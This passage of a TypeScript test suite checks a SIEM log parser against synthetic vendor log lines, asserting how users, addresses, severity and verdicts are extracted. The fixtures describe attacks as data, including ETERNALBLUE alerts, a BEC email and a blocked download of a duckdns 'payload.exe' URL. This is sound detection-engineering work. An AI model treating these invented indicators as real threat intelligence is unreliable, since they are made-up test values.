  ok(vcQuiet?.level === "info" && vcQuiet?.user === "ops" && vcQuiet?.fields?.userDomain === "VSPHERE.LOCAL",
    `3ce: powering on a VM is not a permission change (got ${vcQuiet?.level})`);

  // kafka.authorizer.logger writes one fixed sentence and nothing spoke it —
  // no `src=`, no `user=`, no `msg=` for the generic extractors to find.
  const kf: any = parseLogLine("<134>Aug 20 14:10:00 kafka-1 kafka-authorizer: [2026-08-20 14:10:00,114] INFO Principal = User:svc-etl is Denied Operation = Read from host = 203.0.113.66 on resource = Topic:LITERAL:payments-pii for request = Fetch with resourceRefCount = 1 (kafka.authorizer.logger)");
  ok(kf?.sourceIp === "203.0.113.66" && kf?.level === "warn",
    `3ce: a denied read states where it came from (got ${kf?.sourceIp}/${kf?.level})`);
  ok(kf?.user === "svc-etl",
    `3ce: the principal is the account, not "User:" plus the account (got ${kf?.user})`);
  ok(kf?.fields?.outcome === "failure" && kf?.fields?.targetObject === "Topic:LITERAL:payments-pii",
    `3ce: the topic denied and the outcome are columns (got ${JSON.stringify(kf?.fields)})`);
  const kfOk: any = parseLogLine("<134>Aug 20 14:11:00 kafka-1 kafka-authorizer: [2026-08-20 14:11:00,114] DEBUG Principal = User:svc-etl is Allowed Operation = Read from host = 10.4.2.9 on resource = Topic:LITERAL:events for request = Fetch with resourceRefCount = 1 (kafka.authorizer.logger)");
  ok(kfOk?.fields?.outcome === "success" && kfOk?.level !== "warn",
    `3ce: an allowed read is not a denial (got ${kfOk?.level}/${JSON.stringify(kfOk?.fields?.outcome)})`);
}

// ── 3cf. A word, a pipe, three digits, and a hostname ──────────────────────
{
  // SAP: the separator class was `[=:\s]+`, so a BARE SPACE counted and any
  // English sentence containing the word "user" handed over its next word.
  // SM20's own wording produced `user=master`.
  const sap: any = parseLogLine("<134>Aug 20 14:50:00 sapprd SAP: AU1 20260820 145000 SAPPRD 000 DDIC 001 SU01 Terminal=10.4.9.31 User master record for user JRIVERA changed: role SAP_ALL assigned");
  ok(sap?.user === "JRIVERA",
    `3cf: "User master record" does not name a user called master (got ${sap?.user})`);
  ok(/SAP_ALL/.test(String(sap?.message ?? "")) && sap?.level === "warn",
    `3cf: granting SAP_ALL is the event, and it is not routine (got ${sap?.level} ${sap?.message})`);
  ok(!/\w+=\s(?:\w+=|$)/.test(String(sap?.message ?? "")),
    `3cf: no empty tcode=/client= assignments (got ${sap?.message})`);
  // An explicit key still wins, and a line with no principal names none.
  const sapKv: any = parseLogLine("<134>Aug 20 14:51:00 sapprd SAP: AU5 Logon failed user=BADGUY tcode=SU01 client=001 Terminal=10.4.9.32");
  ok(sapKv?.user === "BADGUY" && sapKv?.level === "warn",
    `3cf: the explicit key is still read (got ${sapKv?.user})`);
  // …and the same prose trap in the generic syslog path, which is where a line
  // like this actually lands. TWO harvests of the space-separated shape had
  // grown separate stop-lists, so a word stopped in one still arrived through
  // the other: "for the user directory service" wrote `directory` into the user
  // column of a record that names no principal at all. One shared list now.
  const proseNone: any = parseLogLine("<134>Aug 20 14:52:00 sapprd SAP: AU3 RFC call succeeded for the user directory service");
  ok(!proseNone?.user,
    `3cf: a sentence mentioning "the user" names nobody (got ${proseNone?.user})`);
  const proseNone2: any = parseLogLine("<134>Aug 20 14:53:00 app01 svc: warning - user session expired, no user data found");
  ok(!proseNone2?.user,
    `3cf: "user session" and "user data" are not accounts (got ${proseNone2?.user})`);
  // A real space-separated principal is still harvested.
  const proseUser: any = parseLogLine("<134>Aug 20 14:54:00 print01 cupsd: Sent 3 pages for user alice");
  ok(proseUser?.user === "alice",
    `3cf: a genuine "for user alice" still names alice (got ${proseUser?.user})`);

  // The shared actor/verdict extractors did not treat `|` as a delimiter, and
  // a great many products are pipe-delimited with no surrounding spaces.
  const tan: any = parseLogLine("<134>Aug 20 14:48:00 tanium1 Tanium: TaniumAudit|user=ACME\\jrivera|action=Blocked|object=Get Process Details|source_ip=10.4.9.31|result=Success");
  ok(tan?.user === "jrivera" && tan?.fields?.userDomain === "ACME",
    `3cf: a pipe ends the username (got ${tan?.user})`);
  // …and this is the sharper half: with no `|` terminator the verdict capture
  // could not end at the pipe, so it skipped the real `action=Blocked` and
  // matched the LATER `result=Success` key instead — a blocked event reporting
  // its outcome as a success.
  ok(!/^success$/i.test(String(tan?.action ?? "")),
    `3cf: a blocked event does not report Success (got ${tan?.action})`);
  // Space-delimited and JSON bodies must be untouched by that change.
  const sp: any = parseLogLine("<134>Aug 20 14:49:00 host product action=blocked src=203.0.113.9 user=bob msg=denied");
  ok(String(sp?.action ?? "").length > 0 && sp?.user === "bob",
    `3cf: the space-delimited form still reads (got ${sp?.action}/${sp?.user})`);

  // Ivanti Connect Secure message ids are FIVE digits; the guard — and the
  // dispatch pre-filter's own copy of it — asked for eight, so no real ICS
  // record ever matched that alternative.
  const ics: any = parseLogLine("<134>Aug 20 14:36:00 vpn1 ive[9911]: 2026-08-20 14:36:00 - vpn1 - [203.0.113.90] Root::jrivera(Users)[] - AUT24326: Primary authentication failed for jrivera/AD-acme from 203.0.113.90");
  ok(String(ics?.source ?? "") === "pulse-secure-vpn" && ics?.category === "vpn",
    `3cf: an ICS authentication failure reaches the VPN parser (got ${ics?.parserUsed})`);
  ok(ics?.user === "jrivera",
    `3cf: the realm-qualified positional form still names the account (got ${ics?.user})`);
  ok(/^(?:deny|block)/.test(String(ics?.action ?? "")) && ics?.level === "warn",
    `3cf: a failed VPN authentication is a denial (got ${ics?.action}/${ics?.level})`);

  // Meraki: the parser's guard had been widened to accept a model-number
  // hostname and the dispatch pre-filter had not — so the parser was never
  // called. The comment above that pre-filter predicts exactly this.
  const mer: any = parseLogLine("<134>1 1787070600.114 MX84-BRANCH security_event ids_alerted signature=1:2025644:3 priority=1 timestamp=1787070600.114 dhost=10.4.2.20 direction=ingress protocol=tcp src=203.0.113.66:44231 dst=10.4.2.20:445 message: ET EXPLOIT Possible ETERNALBLUE MS17-010 Echo Response");
  ok(String(mer?.source ?? "") === "meraki" && mer?.category === "ids",
    `3cf: an IDS alert from an MX84 is a Meraki IDS alert (got ${mer?.parserUsed}/${mer?.category})`);
  ok(mer?.sourceIp === "203.0.113.66" && mer?.destinationIp === "10.4.2.20",
    `3cf: …with both endpoints (got ${mer?.sourceIp} → ${mer?.destinationIp})`);
  ok(mer?.level === "error" && /ETERNALBLUE/.test(String(mer?.message ?? "")),
    `3cf: priority 1 is the top of Meraki's scale (got ${mer?.level})`);
  // The lower-cased hyphenated hostname the pre-filter already knew still works.
  const mer2: any = parseLogLine("<134>1 1787070700.114 mx-branch-01 security_event ids_alerted signature=1:2019401:3 priority=2 src=203.0.113.67:1234 dst=10.4.2.21:80 message: ET POLICY suspicious download");
  ok(String(mer2?.source ?? "") === "meraki",
    `3cf: the hyphenated hostname still routes (got ${mer2?.parserUsed})`);
}

// ── 3cg. Two products that said almost nothing, two that said none ─────────
{
  // Sophos XG states the rule that fired and where the traffic came from, and
  // the fallback message used neither: a denied inbound RDP attempt from Russia
  // rendered as the two words "Firewall Deny".
  const xg: any = parseLogLine('<30>device="SFW" date=2026-08-20 time=14:32:00 timezone="UTC" device_name="XGS2100" log_id=010101600001 log_type="Firewall" log_component="Firewall Rule" log_subtype="Denied" status="Deny" fw_rule_id=12 in_interface="Port2" src_ip=203.0.113.66 src_country_code=RUS dst_ip=10.4.2.20 protocol="TCP" src_port=44231 dst_port=3389 packets=1 bytes=60');
  ok(/203\.0\.113\.66:44231/.test(String(xg?.message ?? "")) && /10\.4\.2\.20:3389/.test(String(xg?.message ?? "")),
    `3cg: a firewall denial names what it denied (got ${xg?.message})`);
  // Sophos XG sends `fw_rule_id=12` — an id by its own key name — so it is
  // pinned on `ruleId`, where the routing now files a bare number.
  ok(xg?.fields?.sourceCountry === "RUS" && xg?.fields?.ruleId === "12",
    `3cg: the rule that fired and where it came from (got ${JSON.stringify(xg?.fields)})`);
  // Sophos writes `R1` for "no country" (a reserved/private address) — it is a
  // placeholder, not a country, and must not be reported as one.
  const xgLocal: any = parseLogLine('<30>device="SFW" date=2026-08-20 time=14:33:00 device_name="XGS2100" log_type="Firewall" log_subtype="Allowed" status="Allow" fw_rule_id=3 src_ip=10.4.2.9 src_country_code=R1 dst_ip=10.4.2.20 protocol="TCP" src_port=5100 dst_port=443');
  ok(!xgLocal?.fields?.sourceCountry && !/R1/.test(String(xgLocal?.message ?? "")),
    `3cg: R1 is Sophos' spelling of "no country" (got ${xgLocal?.fields?.sourceCountry})`);

  // Snort 3's syslog output omits the `[**]` markers, so the message capture
  // runs to `{PROTO}` and already CONTAINS the bracketed classification —
  // which was then appended a second time.
  const sn: any = parseLogLine('<33>Aug 20 14:34:00 ids1 snort[1122]: [1:2025644:3] "ET EXPLOIT Possible ETERNALBLUE MS17-010 Echo Response" [Classification: A Network Trojan was detected] [Priority: 1] {TCP} 203.0.113.66:44231 -> 10.4.2.20:445');
  const snClassCount = (String(sn?.message ?? "").match(/A Network Trojan was detected/g) || []).length;
  ok(snClassCount === 1,
    `3cg: the classification appears once, not twice (got ${snClassCount}: ${sn?.message})`);
  ok(/ETERNALBLUE/.test(String(sn?.message ?? "")) && sn?.level === "error",
    `3cg: …and the signature and its priority survive (got ${sn?.level})`);

  // PingFederate: only the JSON shape had a parser, and audit.log is what the
  // product actually writes. A FAILED SSO assertion reached generic syslog.
  const pf: any = parseLogLine("<134>Aug 20 14:38:00 pf1 PingFederate: 2026-08-20 14:38:00,114| tracking-id:9f2b| subject:jrivera| ip:203.0.113.90| app:SP-Salesforce| connectionid:acme:sp| protocol:SAML20| role:IdP| status:failure| adapterid:HTMLForm| description:Authentication failed");
  ok(String(pf?.source ?? "") === "pingfederate" && pf?.category === "authentication",
    `3cg: audit.log is PingFederate's own default layout (got ${pf?.parserUsed})`);
  ok(pf?.user === "jrivera" && pf?.sourceIp === "203.0.113.90" && pf?.fields?.outcome === "failure",
    `3cg: subject, address and outcome (got ${pf?.user}/${pf?.sourceIp}/${JSON.stringify(pf?.fields?.outcome)})`);
  ok(pf?.level === "warn" && /SP-Salesforce/.test(String(pf?.message ?? "")),
    `3cg: a failed federation names the service provider (got ${pf?.level})`);
  const pfOk: any = parseLogLine("<134>Aug 20 14:39:00 pf1 PingFederate: 2026-08-20 14:39:00,114| tracking-id:9f2c| subject:jrivera| ip:10.4.2.9| app:SP-Salesforce| protocol:SAML20| role:IdP| status:success| adapterid:HTMLForm");
  ok(pfOk?.level === "info" && pfOk?.fields?.outcome === "success",
    `3cg: a successful assertion is not a failure (got ${pfOk?.level})`);
  // The gate needs subject AND status — naming the product is not enough.
  const pfNot: any = parseLogLine("<134>Aug 20 14:40:00 pf1 systemd: Started PingFederate service.");
  ok(String(pfNot?.source ?? "") !== "pingfederate" || pfNot?.parserUsed !== "pingfederate-audit",
    `3cg: a line that merely mentions PingFederate is not an audit record (got ${pfNot?.parserUsed})`);

  // InsightIDR had no parser, so its own `priority` — the whole of its triage —
  // went unread and a HIGH alert arrived at info.
  const idr: any = parseLogLine(JSON.stringify({ alert_type: "Attacker Behavior Detected",
    alert_id: "9f2b", title: "Suspicious Authentication - Ingress From Disallowed Country",
    priority: "HIGH", created_at: "2026-08-20T14:46:00Z", disposition: "UNDECIDED",
    actors: [{ type: "USER", name: "jrivera" }], source_ip: "203.0.113.90",
    target_asset: "vpn1", rrn: "rrn:idr:us:acme:alert:9f2b" }));
  ok(String(idr?.source ?? "") === "insightidr" && idr?.level === "error",
    `3cg: HIGH is not informational (got ${idr?.parserUsed}/${idr?.level})`);
  ok(idr?.user === "jrivera" && idr?.hostname === "vpn1" && idr?.sourceIp === "203.0.113.90",
    `3cg: the actor, the asset and the address (got ${idr?.user}/${idr?.hostname})`);
  // A detection product REPORTS; naming an allow/deny would state an
  // enforcement decision InsightIDR never made.
  ok(!idr?.action,
    `3cg: a detection product does not render a verdict (got ${idr?.action})`);
  const idrLow: any = parseLogLine(JSON.stringify({ alert_type: "Notable Behavior",
    title: "First time admin activity", priority: "LOW", created_at: "2026-08-20T14:47:00Z",
    rrn: "rrn:idr:us:acme:alert:9f2c" }));
  ok(idrLow?.level === "info",
    `3cg: LOW stays low, or the banding is decoration (got ${idrLow?.level})`);
}

// ── 3ch. Second formats, third fields, and one more wrong vendor ───────────
{
  // Abnormal's gate demanded a `severity` the product does not send — its
  // Threat Log grades by attackType and attackedParty, not by a severity word.
  // So a documented BEC failed it and fell through to the O365 message-trace
  // gate, which accepts any record carrying a sender or a recipient, and an
  // auto-remediated Billing Account Update Fraud was filed as a plain message
  // trace at `info` under a different vendor's name.
  const abx: any = parseLogLine(JSON.stringify({ threatId: "9f2b", abxMessageId: 1,
    subject: "Updated wire instructions", fromAddress: "billing@invoice-acme.co",
    toAddresses: "ap@acme.com", recipientAddress: "ap@acme.com",
    attackType: "Billing Account Update Fraud", attackStrategy: "Impersonation: Brand",
    attackVector: "Text", impersonatedParty: "Vendor", remediationStatus: "Auto-Remediated",
    receivedTime: "2026-08-20T15:14:00Z", senderIpAddress: "203.0.113.66",
    attackedParty: "VIP" }));
  ok(String(abx?.source ?? "") === "abnormal-security",
    `3ch: a record with Abnormal's own attackType is an Abnormal record (got ${abx?.parserUsed})`);
  ok(abx?.level === "error" && abx?.sourceIp === "203.0.113.66",
    `3ch: money-movement fraud against a VIP is not informational (got ${abx?.level}/${abx?.sourceIp})`);
  ok(abx?.user === "ap@acme.com" && abx?.fields?.senderAddress === "billing@invoice-acme.co",
    `3ch: the targeted account is ours; the sender is named, not promoted (got ${abx?.user})`);
  // A record that DOES carry a severity still reads it, and a non-fraud attack
  // type at low severity is not forced up to error.
  const abxLow: any = parseLogLine(JSON.stringify({ threatId: "9f2c", attackType: "Spam",
    severity: "low", recipientAddress: "ap@acme.com", fromAddress: "news@example.com",
    receivedTime: "2026-08-20T15:15:00Z" }));
  ok(abxLow?.level === "info",
    `3ch: a low-severity spam is still low (got ${abxLow?.level})`);

  // Artifactory ships TWO access formats and only the space-delimited
  // request.log shape was handled; artifactory-access.log is pipe-delimited.
  const art: any = parseLogLine("<134>Aug 20 15:04:00 artifactory1 artifactory: 20260820150400|9f2b|DOWNLOAD|jrivera/203.0.113.9|libs-release-local:com/acme/payments-api/1.4.0/payments-api-1.4.0.jar|442000");
  ok(art?.user === "jrivera",
    `3ch: the pipe-delimited access log names who took the artifact (got ${art?.user})`);
  ok(/payments-api-1\.4\.0\.jar/.test(String(art?.message ?? "")),
    `3ch: …and which artifact (got ${art?.message})`);
  ok(!/\bby\s*$/.test(String(art?.message ?? "")),
    `3ch: no dangling "by" when the account is unknown (got ${art?.message})`);

  // Grafana states the account being tried in `login=` and the peer in
  // `remote_addr=`, and neither was read.
  const gf: any = parseLogLine('<134>Aug 20 15:08:00 grafana1 grafana: t=2026-08-20T15:08:00.114Z level=error msg="Invalid username or password" logger=authn.service error="invalid password" remote_addr=203.0.113.90 login=admin');
  ok(gf?.user === "admin" && gf?.sourceIp === "203.0.113.90",
    `3ch: a failed Grafana login names the account and the peer (got ${gf?.user}/${gf?.sourceIp})`);
  ok(gf?.fields?.outcome === "failure",
    `3ch: …and states the outcome (got ${JSON.stringify(gf?.fields)})`);
  // An ordinary Grafana line gets no verdict invented for it.
  const gfOk: any = parseLogLine('<134>Aug 20 15:09:00 grafana1 grafana: t=2026-08-20T15:09:00.114Z level=info msg="Request Completed" method=GET path=/api/health status=200');
  ok(!gfOk?.action && !gfOk?.fields?.outcome,
    `3ch: a health check is not an authentication decision (got ${gfOk?.action})`);

  // RabbitMQ writes its own fixed sentence for a rejected connection, and none
  // of the generic extractors speak it.
  const mq: any = parseLogLine("<134>Aug 20 15:10:00 mq1 rabbitmq: 2026-08-20 15:10:00.114 [error] <0.912.0> Error on AMQP connection <0.912.0> (203.0.113.66:44231 -> 10.4.2.30:5672, state: starting): PLAIN login refused: user 'guest' - invalid credentials");
  ok(mq?.user === "guest" && mq?.sourceIp === "203.0.113.66",
    `3ch: a refused AMQP login names the principal and the peer (got ${mq?.user}/${mq?.sourceIp})`);
  ok(mq?.level === "error" && mq?.category === "authentication" && mq?.fields?.outcome === "failure",
    `3ch: the broker said [error]; it is not info (got ${mq?.level}/${mq?.category})`);
  ok(/invalid credentials/.test(String(mq?.message ?? "")),
    `3ch: …and why it was refused (got ${mq?.message})`);

  // Snyk's WEBHOOK payload — what a SIEM actually receives — had no parser, so
  // its own severity went unread.
  const sy: any = parseLogLine(JSON.stringify({ project: { id: "p1", name: "acme/payments-api", origin: "github" },
    org: { id: "o1", name: "acme" },
    newIssues: [{ id: "SNYK-JS-LODASH-1", issueType: "vuln", pkgName: "lodash",
      pkgVersions: ["4.17.15"], priorityScore: 900,
      issueData: { id: "SNYK-JS-LODASH-1", title: "Prototype Pollution", severity: "critical",
        cvssScore: 9.8, identifiers: { CVE: ["CVE-2020-8203"] }, exploitMaturity: "mature" } }] }));
  ok(String(sy?.source ?? "") === "snyk" && sy?.level === "error",
    `3ch: a CRITICAL Snyk finding is not informational (got ${sy?.parserUsed}/${sy?.level})`);
  ok(sy?.fields?.cveId === "CVE-2020-8203" && sy?.fields?.cvssScore === 9.8
     && sy?.fields?.exploitMaturity === "mature",
    `3ch: the CVE, the score and whether an exploit exists (got ${JSON.stringify(sy?.fields)})`);
  // A scanner REPORTS; it permits and denies nothing.
  ok(!sy?.action,
    `3ch: a vulnerability scanner renders no verdict (got ${sy?.action})`);
  const syLow: any = parseLogLine(JSON.stringify({ project: { name: "acme/site" },
    newIssues: [{ pkgName: "ms", issueData: { title: "ReDoS", severity: "low" } }] }));
  ok(syLow?.level === "info",
    `3ch: a low finding stays low (got ${syLow?.level})`);
  // The existing flat API-issue parser is untouched — the two shapes are disjoint.
  const syFlat: any = parseLogLine(JSON.stringify({ id: "SNYK-JS-MINIMIST-2", severity: "high",
    packageName: "minimist", version: "1.2.5", title: "Prototype Pollution",
    disclosureTime: "2026-08-20T15:00:00Z" }));
  ok(String(syFlat?.source ?? "") === "snyk" && syFlat?.level === "error",
    `3ch: the flat Snyk API issue object still parses (got ${syFlat?.parserUsed})`);
}

// ── 3ci. Gates that named no vendor, and two that named the wrong one ──────
{
  // `threat_name` + `threat_type` is what EVERY AV and SASE product calls the
  // same pair, so the ESET gate read as "any JSON naming a threat and its
  // type" — and a Cato Networks anti-malware BLOCK was claimed by it. Cato's
  // own gate meanwhile keyed on `obj.cato` / `vendor: "cato"`, markers no
  // deployment sends, so the record it should have taken was declined.
  const cato: any = parseLogLine(JSON.stringify({ event_type: "Security",
    event_sub_type: "Anti Malware", time: 1787076540000, src_ip: "10.4.9.22",
    dest_ip: "203.0.113.66", src_site_name: "HQ", dest_country: "RU", action: "Block",
    threat_name: "Trojan.GenericKD", threat_type: "Malware", threat_verdict: "Malicious",
    file_name: "invoice.exe", user_name: "jrivera@acme.com", rule_name: "Anti-Malware Default" }));
  ok(!/eset/i.test(String(cato?.source ?? "") + String(cato?.parserUsed ?? "")),
    `3ci: naming a threat and its type is not an ESET marker (got ${cato?.parserUsed})`);
  ok(/cato/i.test(String(cato?.source ?? "")) && cato?.level === "error",
    `3ci: a blocked Trojan on a SASE fabric is not informational (got ${cato?.source}/${cato?.level})`);
  ok(cato?.user === "jrivera@acme.com" && cato?.sourceIp === "10.4.9.22"
     && cato?.destinationIp === "203.0.113.66" && /^block/i.test(String(cato?.action ?? "")),
    `3ci: the user, both addresses and the verdict (got ${cato?.user}/${cato?.action})`);
  // A genuine ESET record is still claimed — the gate was narrowed, not removed.
  const eset: any = parseLogLine(JSON.stringify({ event_type: "Threat_Event",
    threat_name: "Win32/Agent.ABC", threat_type: "Trojan", ipv4: "10.4.9.22",
    hostname: "WKS-22", scanner_id: "On-demand scanner" }));
  ok(/eset/i.test(String(eset?.source ?? "")),
    `3ci: a record carrying ESET's own markers is still ESET (got ${eset?.parserUsed})`);

  // ForeScout wrote the endpoint's ADDRESS under `Host=`, so an IP sat in the
  // hostname column while `sourceIp` stayed empty and the message rendered a
  // bare `ip=` beside it. `Action="Assign to VLAN"` was also truncated at the
  // space inside its own quotes, and the RULE — why the policy matched — was
  // dropped entirely.
  const fs: any = parseLogLine('<134>Aug 20 16:02:00 fs1 CounterACT: Policy="Corporate Compliance" Rule="Antivirus Not Running" Action="Assign to VLAN" Host=10.4.9.44 MAC=00:50:56:9f:2b:11 User=jrivera Segment="Corp-Wired" Status=Match');
  // This asserted `!hostname`, which was a PROXY for the property it names: the
  // address must not be in the hostname column. Emptiness stopped standing for
  // that once parseLogLine began filling the column from the syslog header —
  // `fs1`, the appliance that sent the record, is the right answer and the one
  // this line states. Assert the address is not there, and that the device is.
  ok(fs?.sourceIp === "10.4.9.44" && fs?.hostname !== "10.4.9.44",
    `3ci: an address under Host= is an address (got ip=${fs?.sourceIp} host=${fs?.hostname})`);
  ok(fs?.hostname === "fs1",
    `3ci: …and the appliance that sent it is the host (got ${JSON.stringify(fs?.hostname)})`);
  ok(fs?.action === "assign to vlan" && fs?.level === "warn",
    `3ci: the whole quoted action, and quarantining is enforcement (got ${fs?.action}/${fs?.level})`);
  ok(fs?.fields?.ruleName === "Antivirus Not Running" && fs?.user === "jrivera",
    `3ci: the rule that matched and who it matched on (got ${JSON.stringify(fs?.fields)})`);
  ok(!/\w+=\s(?:\w+=|$)/.test(String(fs?.message ?? "")),
    `3ci: no empty ip=/policy= assignments (got ${fs?.message})`);

  // Terraform Cloud's gate expected a JSON:API `attributes` wrapper; the audit
  // trail returns the documented element shape, so the whole trail reached the
  // generic JSON fallback.
  const tfc: any = parseLogLine(JSON.stringify({ id: "9f2b", version: "0", type: "Change",
    timestamp: "2026-08-20T15:02:00Z",
    auth: { accessor_id: "user-abc", description: "svc-deploy", type: "Team Token", organization_id: "org-acme" },
    request: { id: "req-1" },
    resource: { id: "ws-prod-payments", type: "workspace", action: "update",
      meta: { attribute: "execution_mode", new_value: "local", old_value: "remote" } } }));
  ok(String(tfc?.source ?? "") === "terraform-cloud" && tfc?.user === "svc-deploy",
    `3ci: the audit element shape is Terraform Cloud (got ${tfc?.parserUsed}/${tfc?.user})`);
  ok(/execution_mode: remote → local/.test(String(tfc?.message ?? "")) && tfc?.level === "warn",
    `3ci: moving a workspace to LOCAL execution is not a setting change (got ${tfc?.level})`);

  // Illumio's gate required `pce_fqdn`, which appears on the SIEM-export shape
  // only, so a segmentation-POLICY change reached no Illumio parser.
  const ill: any = parseLogLine(JSON.stringify({ href: "/orgs/1/events/9f2b",
    timestamp: "2026-08-20T15:12:00Z", event_type: "sec_policy.update", status: "success",
    created_by: { user: { username: "jrivera@acme.com", href: "/users/1" } },
    action: { uuid: "a1", api_endpoint: "/api/v2/orgs/1/sec_policy", api_method: "POST",
      src_ip: "10.4.9.31", http_status_code: 201 },
    resource_changes: [{ resource: { rule_set: { name: "PCI-Segmentation" } }, change_type: "update" }] }));
  ok(String(ill?.source ?? "") === "illumio" && ill?.user === "jrivera@acme.com",
    `3ci: the auditable-events shape is Illumio (got ${ill?.parserUsed}/${ill?.user})`);
  ok(ill?.fields?.policyName === "PCI-Segmentation" && ill?.sourceIp === "10.4.9.31",
    `3ci: which rule set was edited, and from where (got ${JSON.stringify(ill?.fields)})`);
  // On the API shape `action` is an OBJECT (the HTTP call), not a verdict —
  // handing it to a string field would write "[object Object]" into the
  // outcome column.
  ok(typeof ill?.action !== "object" && !/object Object/.test(String(ill?.action ?? "")),
    `3ci: an action object is not a verdict (got ${ill?.action})`);

  // Armis appended every clause whether or not the record carried it.
  const arm: any = parseLogLine(JSON.stringify({ alertId: 4412, type: "Policy Violation",
    severity: "High", title: "Medical device communicating with external IP",
    time: "2026-08-20T16:06:00Z", status: "Unhandled",
    deviceIds: [991], policyTitle: "No External Comms for Medical",
    destinationEndpoints: ["203.0.113.66"], sourceEndpoints: ["10.30.1.55"],
    mitreAttackLabels: ["Exfiltration"] }));
  ok(!/=\?(?:\s|$)/.test(String(arm?.message ?? "")),
    `3ci: an absent field is absent, not a value of "?" (got ${arm?.message})`);
  ok(arm?.sourceIp === "10.30.1.55" && arm?.destinationIp === "203.0.113.66",
    `3ci: "communicating with an external IP" says with which (got ${arm?.sourceIp} → ${arm?.destinationIp})`);
}

// ── 3cj. Three products whose own payload never names them ─────────────────
{
  // KnowBe4's marker list named none of the fields the product sends. `pst_id`
  // is its Phishing Security Test identifier and `phish_prone_percentage` its
  // own metric; `campaign_id` is the spelling its API uses. Without them a real
  // "Clicked Link" was declined and reached the generic JSON handler.
  const kb: any = parseLogLine(JSON.stringify({ id: 4412, campaign_id: 1, pst_id: 9911,
    user: { id: 1, first_name: "J", last_name: "Rivera", email: "jrivera@acme.com" },
    event_type: "Clicked Link", ip: "10.4.9.22", browser: "Chrome", os: "Windows",
    event_time: "2026-08-20T16:14:00Z", phish_prone_percentage: 42,
    template: { id: 1, name: "Payroll Update Required" } }));
  ok(String(kb?.source ?? "") === "knowbe4" && kb?.user === "jrivera@acme.com",
    `3cj: the target is nested under user.email (got ${kb?.parserUsed}/${kb?.user})`);
  ok(kb?.level === "warn" && /Payroll Update Required/.test(String(kb?.message ?? "")),
    `3cj: taking the bait is not informational (got ${kb?.level})`);
  ok(!/campaign=""|clicked=\s|risk=0/.test(String(kb?.message ?? "")),
    `3cj: no values the record never made (got ${kb?.message})`);
  // Typing credentials into the simulated page is worse than clicking.
  const kbData: any = parseLogLine(JSON.stringify({ pst_id: 9912, event_type: "Data Entered",
    user: { email: "jrivera@acme.com" }, event_time: "2026-08-20T16:15:00Z",
    template: { name: "Payroll Update Required" } }));
  ok(kbData?.level === "error",
    `3cj: credentials typed outrank a click (got ${kbData?.level})`);
  // Merely opening the email is not taking the bait.
  const kbOpen: any = parseLogLine(JSON.stringify({ pst_id: 9913, event_type: "Opened Email",
    user: { email: "jrivera@acme.com" }, event_time: "2026-08-20T16:16:00Z",
    template: { name: "Payroll Update Required" } }));
  ok(kbOpen?.level === "info",
    `3cj: opening the email is still info (got ${kbOpen?.level})`);

  // DocuSign's Connect webhook never names the vendor anywhere in the payload,
  // so a pre-filter keyed on the `doc` 3-gram could never offer it to the
  // parser however the parser's own guard was widened — the two had to move
  // together.
  const ds: any = parseLogLine(JSON.stringify({ event: "envelope-completed", apiVersion: "v2.1",
    uri: "/restapi/v2.1/accounts/1/envelopes/9f2b", generatedDateTime: "2026-08-20T16:08:00Z",
    data: { accountId: "acct-1", envelopeId: "9f2b",
      envelopeSummary: { status: "completed", emailSubject: "Wire authorization - Q3",
        sender: { userName: "cfo@acme.com", ipAddress: "203.0.113.44" },
        recipients: { signers: [{ email: "external@gmail.com", name: "V Smith", status: "completed" }] } } } }));
  ok(/docusign/i.test(String(ds?.source ?? "")),
    `3cj: a Connect webhook is a DocuSign record (got ${ds?.parserUsed})`);
  ok(ds?.user === "cfo@acme.com" && ds?.sourceIp === "203.0.113.44",
    `3cj: the sender is the principal in our directory (got ${ds?.user}/${ds?.sourceIp})`);
  ok(/Wire authorization/.test(String(ds?.message ?? ""))
     && /external@gmail\.com/.test(String(ds?.message ?? "")),
    `3cj: the document and who signed it (got ${ds?.message})`);
  ok(ds?.fields?.recipientAddress === "external@gmail.com",
    `3cj: …and the external signer is a column (got ${JSON.stringify(ds?.fields)})`);

  // BeyondTrust PRA writes the event under the bare key `event=`, and only the
  // two `EventType` spellings were read — so with no event and no verdict the
  // message fell through to the raw syslog line.
  const bt: any = parseLogLine('<134>Aug 20 15:16:00 pra1 BeyondTrust: event=session_start session_id=9f2b jump_item="prod-db-01" user="contractor.smith" user_id=44 remote_ip=203.0.113.99 jump_group="Production Databases" session_type="shell_jump" duration=0');
  ok(!/^BeyondTrust: event=/.test(String(bt?.message ?? "")),
    `3cj: the message is the event, not the syslog line (got ${bt?.message})`);
  ok(bt?.fields?.targetObject === "prod-db-01" && bt?.fields?.site === "Production Databases",
    `3cj: the system reached and the group it belongs to (got ${JSON.stringify(bt?.fields)})`);
  ok(bt?.user === "contractor.smith" && bt?.action === "session_start"
     && bt?.fields?.operation === "shell_jump",
    `3cj: who, what kind of session, and on what (got ${bt?.user}/${bt?.action})`);
}

// ── 3ck. A severity that never varies, and three fields beside it ──────────
{
  // Forcepoint stamps CEF severity 0 on EVERY web transaction, permitted and
  // blocked alike, so a blocked download from a Malicious Web Sites category
  // graded `debug` — below info, below everything — while `act=blocked` sat one
  // field over. Its CEF Name is the generic label "Transaction permitted", and
  // the verdict never reached the message either, so the record stated the
  // OPPOSITE of what happened.
  const fp: any = parseLogLine("CEF:0|Forcepoint|Security|8.5.0|8000|Transaction permitted|0|act=blocked app=https dvc=10.4.2.5 dst=203.0.113.66 dhost=kj3x9nals.duckdns.org src=10.4.9.22 suser=jrivera cs1Label=Policy cs1=Default cs2Label=Category cs2=Malicious Web Sites requestMethod=GET request=https://kj3x9nals.duckdns.org/payload.exe");
  ok(fp?.level === "warn",
    `3ck: a blocked request is not debug because the vendor's severity is 0 (got ${fp?.level})`);
  ok(/action=blocked/.test(String(fp?.message ?? "")),
    `3ck: the message does not say only "permitted" (got ${fp?.message})`);
  // A vendor that DOES grade its severity is never lowered by this.
  const cefHigh: any = parseLogLine("CEF:0|Vendor|Product|1.0|100|Malware detected|9|act=blocked src=10.1.1.5 suser=bob");
  ok(cefHigh?.level === "error",
    `3ck: a severity of 9 still outranks the action floor (got ${cefHigh?.level})`);
  // …and a permitted transaction at severity 0 stays where the vendor put it.
  const cefQuiet: any = parseLogLine("CEF:0|Forcepoint|Security|8.5.0|8000|Transaction permitted|0|act=permitted app=https src=10.4.9.22 suser=jrivera");
  ok(cefQuiet?.level !== "warn",
    `3ck: a permitted transaction is not raised (got ${cefQuiet?.level})`);

  // Vectra's Detect v2 detection object has no top-level src_ip — the source is
  // nested under `src_host`, and `dst_ips` is an array beside it. Both Vectra
